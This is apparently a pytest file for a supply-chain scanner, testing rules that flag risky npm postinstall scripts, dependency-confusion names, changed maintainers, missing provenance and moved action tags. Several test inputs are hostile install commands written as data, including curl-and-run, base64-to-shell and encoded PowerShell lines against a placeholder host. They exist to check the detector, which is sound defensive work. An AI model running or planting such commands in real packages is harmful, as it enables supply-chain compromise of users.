"""DEP010 to DEP016: each fires on the vulnerable sample at the expected line, and none on the repaired one."""
import json

import pytest

from helpers import FIXTURES, materialize
from vibeaudit import deps, supplychain
from vibeaudit.deps import Dep
from vibeaudit.files import Project
from vibeaudit.rules import RULES
from vibeaudit.scanner import Options, scan

NEW = {f"DEP0{n}" for n in range(10, 17)}


def found(root):
    return {(f.file, f.line, f.rule_id) for f in scan(str(root), Options(offline=True, external="none")).findings if f.rule_id in NEW}


def test_vulnerable_sample(tmp_path):
    want = {(f, int(n), r) for f, n, r in (ln.rsplit(":", 2) for ln in (FIXTURES / "vuln_supply_chain.expected").read_text().split())}
    assert found(materialize("vuln_supply_chain", tmp_path)) == want


def test_repaired_sample_is_clean(tmp_path):
    assert found(materialize("fixed_supply_chain", tmp_path)) == set()


def test_rules_are_experimental_and_do_not_gate():
    assert all(RULES[r].maturity == "experimental" and not RULES[r].gates_in_preview for r in NEW)


@pytest.mark.parametrize("cmd", [
    "curl -o /tmp/x https://a.example/x && sh /tmp/x",
    'sh -c "$(curl -fsSL https://a.example/x)"',
    "node -e \"require('https').get('https://a.example')\"",
    "powershell -NoProfile -enc SQBFAFgA",
    "echo aGk= | base64 -d | sh",
])
def test_inline_install_scripts(tmp_path, cmd):
    (tmp_path / "package.json").write_text(json.dumps({"scripts": {"postinstall": cmd}}))
    assert (("package.json", 1, "DEP014") in found(tmp_path)), cmd


@pytest.mark.parametrize("cmd", ["husky install", "node scripts/build.js", "patch-package", "tsc -p .", "node ../../outside.js", "prisma generate && node dist/seed.js"])
def test_ordinary_install_scripts(tmp_path, cmd):
    (tmp_path / "scripts").mkdir()
    (tmp_path / "scripts" / "build.js").write_text("require('child_process').execSync('tsc')\n")
    (tmp_path / "package.json").write_text(json.dumps({"scripts": {"postinstall": cmd}}))
    assert found(tmp_path) == set()


def test_a_private_looking_name_that_is_public():
    seen = []
    ds = [Dep("acme-internal-utils", "npm", "package.json", 3), Dep("internal-ip", "npm", "package.json", 4), Dep("@acme/internal", "npm", "package.json", 5),
          Dep("acme-private", "PyPI", "requirements.txt", 1)]
    supplychain.private_names(ds, {("npm", "acme-internal-utils"): ("ok", None, ""), ("npm", "@acme/internal"): ("ok", None, ""),
                                   ("PyPI", "acme-private"): ("missing", None, "")}, lambda d, rule, *a: seen.append((d.name, rule)))
    assert seen == [("acme-internal-utils", "DEP013")]


def registry(new_user, attested):
    def release(user, has):
        return {"_npmUser": {"name": user}, "dist": {"attestations": {"url": "x"}} if has else {}}
    return {"versions": {"1.0.0": release("ann", True), "1.0.1": release("ann", True), "1.0.2": release("ann", True), "1.1.0": release(new_user, attested)},
            "time": {"1.0.0": "2025-01-01", "1.0.1": "2025-02-01", "1.0.2": "2025-03-01", "1.1.0": "2025-04-01"}}


def test_risk_signals(tmp_path, monkeypatch):
    sha, moved = "0" * 40, "1" * 40
    (tmp_path / ".github" / "workflows").mkdir(parents=True)
    (tmp_path / ".github" / "workflows" / "ci.yml").write_text(f"jobs:\n  a:\n    steps:\n      - uses: o/a@{sha}  # v1.2.3\n")
    answers = {"https://registry.npmjs.org/taken": registry("mallory", False), "https://registry.npmjs.org/fine": registry("ann", True),
               "https://api.github.com/repos/o/a/commits/v1.2.3": {"sha": moved}}
    monkeypatch.setattr(deps, "_get_json", lambda url, data=None: (200, answers[url]) if url in answers else (0, None))
    ds = [Dep("taken", "npm", "package.json", 1, "1.1.0"), Dep("fine", "npm", "package.json", 2, "1.1.0"), Dep("gone", "npm", "package.json", 3, "1.0.0")]
    seen = []
    notes = supplychain.risk_signals(Project(tmp_path), ds, lambda d, rule, msg, sev="", conf="": seen.append((d.name, rule, msg)),
                                     lambda f, line, rule, msg: seen.append((f.rel, rule, msg)))
    assert [(a, b) for a, b, _m in seen] == [("taken", "DEP016"), ("taken", "DEP016"), (".github/workflows/ci.yml", "DEP015")]
    assert "mallory" in seen[0][2] and "provenance" in seen[1][2] and "1" * 12 in seen[2][2]
    assert notes == ["Risk signals of gone could not be read (network)."]


def test_risk_signals_are_opt_in_and_never_offline(tmp_path, monkeypatch):
    monkeypatch.setattr(deps, "_get_json", lambda *a, **k: pytest.fail("network used"))
    (tmp_path / "package.json").write_text('{"dependencies": {"express": "4.18.2"}}')
    assert not deps.DepScanner(Project(tmp_path), print, False).risk_signals
    scan(str(tmp_path), Options(offline=True, external="none", risk_signals=True))
